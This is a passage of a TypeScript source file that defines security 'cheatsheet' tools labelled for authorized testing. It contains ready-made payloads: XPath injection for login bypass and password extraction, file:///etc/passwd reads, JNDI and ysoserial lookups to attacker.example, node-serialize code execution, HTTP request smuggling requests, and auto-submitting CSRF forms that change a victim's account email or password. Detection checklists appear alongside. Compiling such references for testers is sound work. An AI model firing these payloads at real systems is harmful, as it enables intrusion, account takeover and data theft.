                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'LDAP Injection' }),
    },

    // =================XPATH INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'xpath-injection-cheatsheet',
        name: 'XPath Injection Cheatsheet',
        description: 'XPath injection payloads for authentication bypass, extraction and blind testing (for authorized testing)',
        category: 'security',
        keywords: ['xpath', 'xml', 'injection', 'xquery', 'payload', 'blind'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Authentication Bypass', value: 'auth' },
                    { label: 'Boolean', value: 'boolean' },
                    { label: 'Data Extraction', value: 'extraction' },
                    { label: 'Blind', value: 'blind' },
                    { label: 'Advanced / XPath 2.0', value: 'advanced' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                auth: {
                    title: 'Authentication Bypass',
                    items: [
                        `' or '1'='1`,
                        `' or 1=1 or ''='`,
                        `x' or '1'='1`,
                        `' or true() or '`,
                        `admin' or '1'='1`,
                        `' or name()='username' or '`,
                        `' or 1=1 or '`,
                        `') or ('1'='1`,
                        `' or ''='`,
                        `" or "1"="1`,
                    ],
                },
                boolean: {
                    title: 'Boolean',
                    items: [
                        `' or string-length(name(/*))>0 or '`,
                        `' or count(/*)>0 or '`,
                        `' or substring(name(/*[1]),1,1)='r' or '`,
                        `' or contains(name(/*),'user') or '`,
                        `' or 1=1 and '1'='1`,
                        `' or name(/*[1])='users' or '`,
                        `' or count(//user)>0 or '`,
                        `' or string-length(//user[1]/password)>5 or '`,
                    ],
                },
                extraction: {
                    title: 'Data Extraction',
                    items: [
                        `' or name(/*[1]) or '`,
                        `' or name(/*[1]/*[1]) or '`,
                        `' or //user[1]/username/text() or '`,
                        `' or //user[1]/password/text() or '`,
                        `' or count(//user) or '`,
                        `' or string(//user[1]/@id) or '`,
                        `' or substring(//user[1]/password,1,1) or '`,
                        `' or normalize-space(//user[1]/username) or '`,
                        `' or //user[1]/password or '`,
                    ],
                },
                blind: {
                    title: 'Blind',
                    items: [
                        `' or substring(//user[1]/password,1,1)='a' or '`,
                        `' or string-length(//user[1]/password)>5 or '`,
                        `' or contains(//user[1]/password,'a') or '`,
                        `' or //user[1]/password[starts-with(.,'a')] or '`,
                        `' or count(//user[position()=1])>0 or '`,
                        `' or name(/*[1])='users' or '`,
                    ],
                },
                advanced: {
                    title: 'Advanced / XPath 2.0',
                    items: [
                        `' or doc('http://attacker.example/') or '`,
                        `' or doc('file:///etc/passwd') or '`,
                        `' or unparsed-text('file:///etc/passwd') or '`,
                        `' or system-property('xsl:vendor') or '`,
                        `' or function-lookup(QName('http://www.w3.org/2005/xpath-functions','doc'),1)('http://attacker.example/') or '`,
                        `' or resolve-uri('x') or '`,
                        `' or base-uri(/*) or '`,
                        `' or document-uri(/*) or '`,
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                auth: 'Authentication Bypass',
                boolean: 'Boolean',
                extraction: 'Data Extraction',
                blind: 'Blind',
                advanced: 'Advanced / XPath 2.0',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('XPath Injection Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'XPath Injection' }),
    },

    // =================DESERIALIZATION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'deserialization-cheatsheet',
        name: 'Deserialization Cheatsheet',
        description: 'Insecure deserialization detection and exploitation payloads across Java, PHP, Python, .NET, Node and Ruby (for authorized testing)',
        category: 'security',
        keywords: ['deserialization', 'serialization', 'pickle', 'ysoserial', 'phpggc', 'viewstate', 'gadget', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'platform',
                type: 'select',
                label: 'Platform',
                defaultValue: 'all',
                options: [
                    { label: 'All Platforms', value: 'all' },
                    { label: 'Java', value: 'java' },
                    { label: 'PHP', value: 'php' },
                    { label: 'Python', value: 'python' },
                    { label: '.NET', value: 'dotnet' },
                    { label: 'Node.js', value: 'node' },
                    { label: 'Ruby', value: 'ruby' },
                ],
            },
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Detection', value: 'detection' },
                    { label: 'Exploitation Payloads', value: 'exploitation' },
                    { label: 'Tools', value: 'tools' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const platform = S(inputs.platform, 'all');
            const category = S(inputs.category, 'all');

            const platformLabels: Record<string, string> = {
                java: 'Java',
                php: 'PHP',
                python: 'Python',
                dotnet: '.NET',
                node: 'Node.js',
                ruby: 'Ruby',
            };

            const payloads: Record<string, string[]> = {
                java: [
                    `ysoserial CommonsCollections1 'id'`,
                    `ysoserial CommonsCollections5 'id'`,
                    `ysoserial CommonsCollections6 'id'`,
                    `ysoserial CommonsBeanutils1 'id'`,
                    `ysoserial Spring1 'id'`,
                    `ysoserial Groovy1 'id'`,
                    `ysoserial URLDNS 'http://attacker.example/'`,
                    `ysoserial JRMPClient 'attacker.example:1099'`,
                    `java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w0`,
                    '${jndi:ldap://attacker.example/a}',
                    '${jndi:rmi://attacker.example/a}',
                    '${jndi:dns://attacker.example/a}',
                    `rmi://attacker.example:1099/Exploit`,
                    `ldap://attacker.example:1389/Exploit`,
                ],
                php: [
                    `O:4:"User":1:{s:4:"name";s:5:"admin";}`,
                    `a:2:{i:0;s:3:"foo";i:1;s:3:"bar";}`,
                    `O:8:"stdClass":1:{s:3:"cmd";s:2:"id";}`,
                    `__wakeup() / __destruct() / __toString() / __call() / __invoke() / __get() / __set()`,
                    `phar:///tmp/archive.phar/file.txt`,
                    `phpggc Laravel/RCE1 system id`,
                    `phpggc Monolog/RCE1 system id`,
                    `phpggc Symfony/RCE4 system id`,
                    `phpggc Guzzle/FW1 /var/www/html/shell.php /tmp/shell.php`,
                    `session.serialize_handler=php with a crafted session file`,
                    `unserialize(base64_decode('...'))`,
                ],
                python: [
                    `pickle.loads(b"...")`,
                    `cos\\nsystem\\n(S'id'\\ntR.`,
                    `(dp0\\nS'id'\\np1\\nios\\nsystem\\np2\\nRp3\\n.`,
                    `!!python/object/apply:os.system ["id"]`,
                    `!!python/object/apply:subprocess.check_output [["id"]]`,
                    `class Exploit: def __reduce__(self): return (os.system, ("id",))`,
                    `yaml.load(payload, Loader=yaml.Loader)`,
                    `jsonpickle.decode(...)`,
                    `dill.loads(...)`,
                    `joblib.load(...)`,
                    `torch.load(...)`,
                ],
                dotnet: [
                    `AAEAAAD/////AQAAAAAAAAAMAgAAAE...`,
                    `ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "calc"`,
                    `ysoserial.exe -g TextFormattingRunProperties -f LosFormatter -o base64 -c "calc"`,
                    `ysoserial.exe -g WindowsIdentity -f BinaryFormatter -o base64 -c "calc"`,
                    `ObjectStateFormatter / LosFormatter / BinaryFormatter / NetDataContractSerializer / SoapFormatter`,
                    `__VIEWSTATE / __VIEWSTATEGENERATOR / __EVENTVALIDATION`,
                    `machineKey decryption → ViewState RCE`,
                    `TypeConfuseDelegate`,
                    `ActivitySurrogateDisableTypeCheck`,
                    `DataSet gadget`,
                ],
                node: [
                    `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}`,
                    `{"rce":"_$$ND_FUNC$$_function(){return process.mainModule.require('child_process').execSync('id').toString()}()"}`,
                    `node-serialize unserialize()`,
                    `funcster / serialize-javascript eval`,
                    `{"__proto__":{"polluted":true}}`,
                    `{"constructor":{"prototype":{"polluted":true}}}`,
                    `vm.runInNewContext with untrusted input`,
                    `eval / new Function`,
                    `require('child_process').execSync('id')`,
                ],
                ruby: [
                    `Marshal.load(payload)`,
                    `YAML.load(payload) / Psych.load`,
                    `--- !ruby/object:Gem::Requirement\\nrequirements:\\n  !ruby/object:Gem::Version\\n    version: "..."`,
                    `Gem::Requirement / Gem::Installer gadget`,
                    `Universal Deserialisation Gadget for Ruby 2.x-3.x`,
                    `Marshal.dump / Marshal.load`,
                    `JSON.load with create_additions: true`,
                    `Oj.load with mode: :object`,
                    `Rails ActiveSupport::MessageVerifier / MessageEncryptor with a known secret`,
                    `YAML.unsafe_load`,
                ],
            };

            const detection: CheatsheetSection = {
                title: 'Detection',
                items: [
                    'Java: hex aced0005 or base64 rO0AB',
                    'Java: gzip-compressed stream starts with 1f8b',
                    'PHP: O:4:"User":... or a:2:{...}',
                    'Python: pickle protocol 4 starts with bytes 80 04',
                    '.NET: base64 AAEAAAD///// (BinaryFormatter)',
                    '.NET ViewState: /wEPDw...',
                    'Node: _$$ND_FUNC$$_',
                    'Ruby: Marshal starts with bytes 04 08',
                    'YAML: !ruby/object: or !!python/object/apply:',
                    'Check cookies, hidden fields, ViewState, session stores, cache entries and message queues',
                ],
            };

            const tools: CheatsheetSection = {
                title: 'Tools',
                items: [
                    'ysoserial (Java)',
                    'ysoserial.net (.NET)',
                    'PHPGGC (PHP)',
                    'marshalsec (Java JNDI)',
                    'JNDIExploit / JNDI-Injection-Exploit',
                    'pickleassem (Python)',
                    'Freddy (Java deserialization)',
                    'GadgetProbe (Java)',
                    'SerializationDumper (Java)',
                    'Burp extensions: Java Deserialization Scanner, GadgetProbe',
                ],
            };

            const sections: CheatsheetSection[] = [];
            if (category === 'all' || category === 'detection') sections.push(detection);
            if (category === 'all' || category === 'exploitation') {
                const platforms = platform === 'all' ? Object.keys(payloads) : [platform];
                for (const key of platforms) {
                    const items = payloads[key];
                    if (items && items.length > 0) {
                        sections.push({ title: platformLabels[key] ?? key, items });
                    }
                }
            }
            if (category === 'all' || category === 'tools') sections.push(tools);

            return cheatsheetResult('Deserialization Cheatsheet', sections, {
                context: [
                    { label: 'Platform', value: platform === 'all' ? 'All Platforms' : (platformLabels[platform] ?? platform) },
                    { label: 'Category', value: category === 'all' ? 'All Categories' : category },
                ],
            });
        }, { label: 'Deserialization' }),
    },

    // =================PROTOTYPE POLLUTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'prototype-pollution-cheatsheet',
        name: 'Prototype Pollution Cheatsheet',
        description: 'Client-side and server-side prototype pollution payloads, sinks and gadget chains (for authorized testing)',
        category: 'security',
        keywords: ['prototype', 'pollution', 'javascript', 'node', 'proto', 'constructor', 'gadget', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Payloads', value: 'payloads' },
                    { label: 'Filter Bypass', value: 'bypass' },
                    { label: 'Sinks', value: 'sinks' },
                    { label: 'Detection', value: 'detection' },
                    { label: 'Gadget Chains', value: 'gadgets' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                payloads: {
                    title: 'Payloads',
                    items: [
                        `__proto__[isAdmin]=true`,
                        `__proto__.isAdmin=true`,
                        `constructor[prototype][isAdmin]=true`,
                        `constructor.prototype.isAdmin=true`,
                        `{"__proto__":{"isAdmin":true}}`,
                        `{"constructor":{"prototype":{"isAdmin":true}}}`,
                        `{"__proto__":{"polluted":"yes"}}`,
                        `{"__proto__":{"toString":"..."}}`,
                        `{"__proto__":{"isAdmin":true},"__proto__":{"role":"admin"}}`,
                        `?__proto__[isAdmin]=true`,
                        `?constructor[prototype][isAdmin]=true`,
                        `__proto__=x`,
                        `__proto__[toString]=x`,
                        `?__proto__.isAdmin=true`,
                    ],
                },
                bypass: {
                    title: 'Filter Bypass',
                    items: [
                        `__pro__proto__to__`,
                        `constructor[prototype]`,
                        `constructor.prototype`,
                        `prototype`,
                        `%5f%5fproto%5f%5f`,
                        `\\u005f\\u005fproto\\u005f\\u005f`,
                        `__proto__:\\n  isAdmin: true`,
                        `__proto__ in multipart form`,
                        `__proto__[]=x`,
                        `constructor[prototype][polluted]=yes`,
                        `Object.prototype.polluted=yes`,
                        `{"constructor":{"prototype":{"polluted":true}}}`,
                        `{"__proto__":{"__proto__":{"polluted":true}}}`,
                        `{"__proto__":null}`,
                        `{"__proto__":[]}`,
                    ],
                },
                sinks: {
                    title: 'Sinks',
                    items: [
                        `Object.assign({}, JSON.parse(input))`,
                        `_.merge({}, input) / _.defaultsDeep({}, input)`,
                        `$.extend(true, {}, input)`,
                        `Object.create(input)`,
                        `for (const k in input) target[k] = input[k]`,
                        `JSON.parse(input, reviver)`,
                        `yargs / minimist / qs / lodash.merge / merge-deep`,
                        `document.location / window.name / postMessage`,
                        `query-string parse`,
                        `deephas / set-value / assign-deep`,
                    ],
                },
                detection: {
                    title: 'Detection',
                    items: [
                        `({}).polluted === true`,
                        `Object.prototype.polluted`,
                        `({}).toString tampered`,
                        `JSON.stringify(Object.prototype)`,
                        `constructor.prototype`,
                        `Object.getPrototypeOf({})`,
                        `({}).__proto__.polluted`,
                        `console.log(({}).polluted) after each input`,
                        `Server: process.env / child_process gadget`,
                        `Client: document.cookie / fetch interception`,
                    ],
                },
                gadgets: {
                    title: 'Gadget Chains',
                    items: [
                        `Client: innerHTML XSS via a polluted property`,
                        `Client: document.cookie / localStorage`,
                        `Client: fetch / XMLHttpRequest header injection`,
                        `Server: child_process.exec via polluted shell or env`,
                        `Server: process.env.NODE_OPTIONS`,
                        `Server: require('child_process').fork options`,
                        `EJS / Pug / Handlebars template options pollution`,
                        `Express res.render options`,
                        `MongoDB query selector pollution`,
                        `DOMPurify config pollution`,
                        `sanitize-html options`,
                        `axios config pollution`,
                        `lodash.template settings`,
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                payloads: 'Payloads',
                bypass: 'Filter Bypass',
                sinks: 'Sinks',
                detection: 'Detection',
                gadgets: 'Gadget Chains',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('Prototype Pollution Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'Prototype Pollution' }),
    },

    // =================HTTP REQUEST SMUGGLING=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'http-request-smuggling-cheatsheet',
        name: 'HTTP Request Smuggling Cheatsheet',
        description: 'CL.TE, TE.CL, TE.TE and HTTP/2 request smuggling probes (for authorized testing)',
        category: 'security',
        keywords: ['http', 'request', 'smuggling', 'clte', 'tecl', 'desync', 'h2', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'technique',
                type: 'select',
                label: 'Technique',
                defaultValue: 'all',
                options: [
                    { label: 'All Techniques', value: 'all' },
                    { label: 'CL.TE', value: 'clte' },
                    { label: 'TE.CL', value: 'tecl' },
                    { label: 'TE.TE Obfuscation', value: 'tete' },
                    { label: 'HTTP/2 Downgrade', value: 'h2' },
                    { label: 'Detection', value: 'detection' },
                    { label: 'Tools', value: 'tools' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const technique = S(inputs.technique, 'all');

            const sections: Record<string, CheatsheetSection> = {
                clte: {
                    title: 'CL.TE',
                    items: [
                        'POST / HTTP/1.1\nHost: target.example\nContent-Length: 13\nTransfer-Encoding: chunked\n\n0\n\nSMUGGLED',
                        'POST / HTTP/1.1\nHost: target.example\nContent-Length: 6\nTransfer-Encoding: chunked\n\n0\n\nG',
                        'POST / HTTP/1.1\nHost: target.example\nContent-Length: 13\nTransfer-Encoding: chunked\n\n0\n\nGET /admin HTTP/1.1\nHost: target.example\n\n',
                        'POST / HTTP/1.1\nHost: target.example\nContent-Length: 30\nTransfer-Encoding: chunked\n\n0\n\nGET /404 HTTP/1.1\nX: X',
                        'Front end uses Content-Length, back end uses Transfer-Encoding',
                        'Send a benign request first, then the smuggled prefix',
                    ],
                },
                tecl: {
                    title: 'TE.CL',
                    items: [
                        'POST / HTTP/1.1\nHost: target.example\nContent-Length: 3\nTransfer-Encoding: chunked\n\n8\nSMUGGLED\n0\n\n',
                        'POST / HTTP/1.1\nHost: target.example\nContent-Length: 4\nTransfer-Encoding: chunked\n\n5c\nGPOST / HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 15\n\nx=1\n0\n\n',
                        'POST / HTTP/1.1\nHost: target.example\nContent-Length: 6\nTransfer-Encoding: chunked\n\n0\n\nG',
                        'Front end uses Transfer-Encoding, back end uses Content-Length',
                        'Keep the chunk size larger than the declared Content-Length',
                    ],
                },
                tete: {
                    title: 'TE.TE Obfuscation',
                    items: [
                        'Transfer-Encoding: chunked\nTransfer-Encoding: x',
                        'Transfer-Encoding: chunked\nTransfer-Encoding: identity',
                        'Transfer-Encoding : chunked',
                        'Transfer-Encoding:\tchunked',
                        'Transfer-Encoding: xchunked',
                        'Transfer-Encoding: chunked\r\nTransfer-encoding: cow',
                        'Transfer-Encoding: chunked\r\nX: X',
                        'X: X\r\nTransfer-Encoding: chunked',
                        'Transfer-Encoding: chunked\r\nContent-Length: 3',
                        'Transfer-Encoding: identity\r\nTransfer-Encoding: chunked',
                    ],
                },
                h2: {
                    title: 'HTTP/2 Downgrade',
                    items: [
                        'H2.CL: send content-length: 0 with a request body',
                        'H2.TE: transfer-encoding: chunked accepted on an h2c downgrade',
                        'CRLF in a header value: foo: bar\\r\\nTransfer-Encoding: chunked',
                        'CRLF in :path or :authority pseudo-header',
                        'Duplicate :path or :method pseudo-headers',
                        'Content-Length mismatch across H2 and HTTP/1.1',
                        'h2c upgrade with a smuggled HTTP/1.1 body',
                        'Header name with a trailing space: Transfer-Encoding : chunked',
                        'Connection-specific headers forwarded on downgrade',
                        'Test with h2cSmuggler and Burp HTTP Request Smuggler',
                    ],
                },
                detection: {
                    title: 'Detection',
                    items: [
                        'Send a CL.TE probe and measure response time (classic 5–10s delay)',
                        'Compare front-end and back-end parsing with a harmless marker',
                        'Use unique canary strings to see which request consumes them',
                        'Test Connection: keep-alive and Connection: close',
                        'Check for differing 400/501 responses between edge and origin',
                        'Try both HTTP/1.1 and HTTP/2, then force a downgrade',
                        'Vary whitespace, casing and duplicate headers between probes',
                        'Avoid affecting other users; use a dedicated test host',
                    ],
                },
                tools: {
                    title: 'Tools',
                    items: [
                        'Burp Suite HTTP Request Smuggler',
                        'smuggler.py',
                        'h2cSmuggler',
                        'HTTP/2 smuggling research by James Kettle',
                        'Param Miner (header discovery)',
                        'Turbo Intruder for timing probes',
                    ],
                },
            };

            const techniqueLabels: Record<string, string> = {
                all: 'All Techniques',
                clte: 'CL.TE',
                tecl: 'TE.CL',
                tete: 'TE.TE Obfuscation',
                h2: 'HTTP/2 Downgrade',
                detection: 'Detection',
                tools: 'Tools',
            };

            const selected: CheatsheetSection[] = technique === 'all'
                ? Object.values(sections)
                : [sections[technique]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('HTTP Request Smuggling Cheatsheet', selected, {
                context: [{ label: 'Technique', value: techniqueLabels[technique] ?? technique }],
            });
        }, { label: 'HTTP Request Smuggling' }),
    },

    // =================CORS MISCONFIGURATION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'cors-misconfiguration-cheatsheet',
        name: 'CORS Misconfiguration Cheatsheet',
        description: 'Cross-origin resource sharing misconfiguration payloads and checks (for authorized testing)',
        category: 'security',
        keywords: ['cors', 'cross-origin', 'access-control', 'origin', 'credentials', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Origin Reflection', value: 'origin' },
                    { label: 'Null Origin', value: 'nullOrigin' },
                    { label: 'Subdomain / Suffix', value: 'subdomain' },
                    { label: 'Regex Bypass', value: 'regex' },
                    { label: 'Credentials & Wildcard', value: 'credentials' },
                    { label: 'Preflight', value: 'preflight' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                origin: {
                    title: 'Arbitrary Origin Reflection',
                    items: [
                        'Origin: https://attacker.example',
                        'Origin: https://attacker.example:443',
                        'Origin: http://attacker.example',
                        'Origin: https://attacker.example/',
                        'Origin: https://attacker.example?x=1',
                        'Access-Control-Allow-Origin: https://attacker.example',
                        'Access-Control-Allow-Credentials: true',
                    ],
                },
                nullOrigin: {
                    title: 'Null Origin',
                    items: [
                        'Origin: null',
                        'Origin: null\nCookie: session=...',
                        '<iframe sandbox srcdoc="<script>fetch(...)</script>"></iframe>',
                        'data:text/html,<script>fetch(...)</script>',
                        'Access-Control-Allow-Origin: null',
                    ],
                },
                subdomain: {
                    title: 'Subdomain / Suffix Tricks',
                    items: [
                        'Origin: https://target.example.attacker.example',
                        'Origin: https://attacker.example.target.example',
                        'Origin: https://sub.target.example',
                        'Origin: https://target.example.evil',
                        'Origin: https://target.example%60.attacker.example',
                        'Origin: https://target.example.attacker.example:443',
                        'Origin: https://target.example%2eattacker.example',
                        'Origin: https://target.example#@attacker.example',
                    ],
                },
                regex: {
                    title: 'Regex Bypass',
                    items: [
                        'Origin: https://target.example.attacker.example',
                        'Origin: https://attacker.example/?target.example',
                        'Origin: https://target.example%00.attacker.example',
                        'Origin: https://target.example:443@attacker.example',
                        'Origin: https://attacker.example\\target.example',
                        'Origin: https://targetXexample',
                        'Origin: https://target-example',
                    ],
                },
                credentials: {
                    title: 'Credentials & Wildcard',
                    items: [
                        'Access-Control-Allow-Origin: *\nAccess-Control-Allow-Credentials: true',
                        'Access-Control-Allow-Origin: https://attacker.example\nAccess-Control-Allow-Credentials: true',
                        'Access-Control-Allow-Origin: null\nAccess-Control-Allow-Credentials: true',
                        'Access-Control-Allow-Headers: *',
                        'Access-Control-Expose-Headers: *',
                        'Access-Control-Max-Age: 86400',
                        'Missing Vary: Origin',
                    ],
                },
                preflight: {
                    title: 'Preflight',
                    items: [
                        'OPTIONS /api/account HTTP/1.1\nOrigin: https://attacker.example\nAccess-Control-Request-Method: PUT\nAccess-Control-Request-Headers: authorization',
                        'OPTIONS with a disallowed method to see if it is still allowed',
                        'Preflight cache poisoning via Access-Control-Max-Age',
                        'Simple request with text/plain to skip preflight',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Check Access-Control-Allow-Origin reflection for an arbitrary Origin',
                        'Check Access-Control-Allow-Credentials: true',
                        'Check whether null is accepted',
                        'Check whether any subdomain is trusted',
                        'Check regex anchoring and escaping',
                        'Check Vary: Origin on cached responses',
                        'Check sensitive endpoints: profile, tokens, email change',
                        'Check CORS on error responses and redirects',
                        'Use a second browser profile to confirm cross-origin reads',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                origin: 'Origin Reflection',
                nullOrigin: 'Null Origin',
                subdomain: 'Subdomain / Suffix',
                regex: 'Regex Bypass',
                credentials: 'Credentials & Wildcard',
                preflight: 'Preflight',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('CORS Misconfiguration Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'CORS Misconfiguration' }),
    },

    // =================CSRF=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'csrf-cheatsheet',
        name: 'CSRF Cheatsheet',
        description: 'Cross-site request forgery payloads and token/SameSite bypass checks (for authorized testing)',
        category: 'security',
        keywords: ['csrf', 'xsrf', 'cross-site', 'request', 'forgery', 'samesite', 'token', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'HTML Form', value: 'form' },
                    { label: 'GET / Resource', value: 'get' },
                    { label: 'JSON / Method Override', value: 'json' },
                    { label: 'Token Bypass', value: 'token' },
                    { label: 'SameSite Bypass', value: 'samesite' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                form: {
                    title: 'HTML Form',
                    items: [
                        '<form action="https://target.example/account/email" method="POST"><input name="email" value="attacker@example.com"></form><script>document.forms[0].submit()</script>',
                        '<form action="https://target.example/account/password" method="POST"><input name="password" value="P@ssw0rd"></form>',
                        '<form action="https://target.example/admin" method="POST" target="hidden"><iframe name="hidden"></iframe></form>',
                        'Auto-submit with onload: <body onload="document.forms[0].submit()">',
                    ],
                },
                get: {
                    title: 'GET / Resource',
                    items: [
                        '<img src="https://target.example/account/delete?id=1">',
                        '<iframe src="https://target.example/account/delete?id=1"></iframe>',
                        '<link rel="stylesheet" href="https://target.example/account/delete?id=1">',
                        '<script src="https://target.example/account/delete?id=1"></script>',
                        '<a href="https://target.example/account/delete?id=1">Click</a>',
                    ],
                },
                json: {
                    title: 'JSON / Method Override',
                    items: [
                        "fetch('https://target.example/api/account', {method:'POST', mode:'no-cors', headers:{'Content-Type':'text/plain'}, body:'{\"email\":\"attacker@example.com\"}'})",
                        "fetch('https://target.example/api/account', {method:'POST', credentials:'include', headers:{'Content-Type':'application/json'}, body:'{\"email\":\"attacker@example.com\"}'})",
                        `<form action="https://target.example/api/account" method="POST" enctype="text/plain"><input name='{"email":"attacker@example.com","x":"' value='"}'>`,
                        'Method override: _method=DELETE',
                        'X-HTTP-Method-Override: DELETE',
                    ],
                },
                token: {
                    title: 'Token Bypass',
                    items: [
                        'Remove the CSRF token parameter entirely',
                        'Send an empty token',
                        'Reuse a token from another session',
                        'Reuse a token after logout/login',
                        'Use a token that is not tied to the user',
                        'Use a predictable or sequential token',
                        'Double-submit cookie without a signature',
                        'Change the token after validation (race condition)',
                        'Put the token in a header but not in the body',
                        'Use a token from a different content type',
                    ],
                },
                samesite: {
                    title: 'SameSite Bypass',
                    items: [
                        'SameSite=Lax allows top-level GET navigations',
                        'SameSite=None without Secure',
                        'Lax+POST two-minute window in older Chromium',
                        'Cross-site request from a sibling subdomain',
                        'Client-side redirect after a top-level navigation',
                        'window.open + document.write',
                        'Form target to a new window',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Check whether state-changing requests require a token',
                        'Check whether the token is tied to the session',
                        'Check SameSite cookie attributes',
                        'Check Origin and Referer validation',
                        'Check GET, POST, PUT, PATCH and DELETE',
                        'Check JSON, form, multipart and text/plain parsers',
                        'Check logout, email change, password change, MFA and API keys',
                        'Verify with two accounts and a cross-site test page',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                form: 'HTML Form',
                get: 'GET / Resource',
                json: 'JSON / Method Override',
                token: 'Token Bypass',
                samesite: 'SameSite Bypass',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('CSRF Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'CSRF' }),
    },

    // =================CLICKJACKING=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'clickjacking-cheatsheet',
        name: 'Clickjacking Cheatsheet',
        description: 'Clickjacking overlays, frame busting bypasses and header checks (for authorized testing)',
        category: 'security',
        keywords: ['clickjacking', 'ui', 'redress', 'iframe', 'frame', 'x-frame-options', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Overlay', value: 'overlay' },
                    { label: 'Transparent', value: 'transparent' },
                    { label: 'Double Framing', value: 'double' },
                    { label: 'Frame Busting Bypass', value: 'bypass' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                overlay: {
                    title: 'Overlay',
                    items: [
                        '<style>iframe{position:absolute;top:0;left:0;width:100%;height:100%;z-index:2}button{position:absolute;top:420px;left:300px;z-index:1}</style><iframe src="https://target.example/account"></iframe><button>Claim prize</button>',
                        '<div style="position:relative"><iframe src="https://target.example/account" style="opacity:0.5"></iframe><button style="position:absolute;top:0;left:0">Click</button></div>',
                        '<iframe src="https://target.example/account" width="100%" height="100%" style="border:0"></iframe>',
                    ],
                },
                transparent: {
                    title: 'Transparent',
                    items: [
                        'opacity:0.0001 on the iframe',
                        'filter:alpha(opacity=0) for old IE',
                        'pointer-events:none on the iframe and a clickable overlay',
                        'clip-path to hide the iframe edges',
                        'mix-blend-mode:multiply with a transparent overlay',
                    ],
                },
                double: {
                    title: 'Double Framing',
                    items: [
                        'Nest a same-origin iframe inside a cross-origin iframe',
                        'Frame the target from a page on an allowed origin',
                        'Use X-Frame-Options: SAMEORIGIN with a same-origin wrapper',
                        'Use frame-ancestors with a permitted parent',
                        'Chain two redirects to reach the target',
                    ],
                },
                bypass: {
                    title: 'Frame Busting Bypass',
                    items: [
                        'Frame busting via top !== self is bypassed with sandbox="allow-scripts"',
                        'Frame busting via onbeforeunload is bypassed with sandbox',
                        'Frame busting via X-Frame-Options is bypassed if the header is missing',
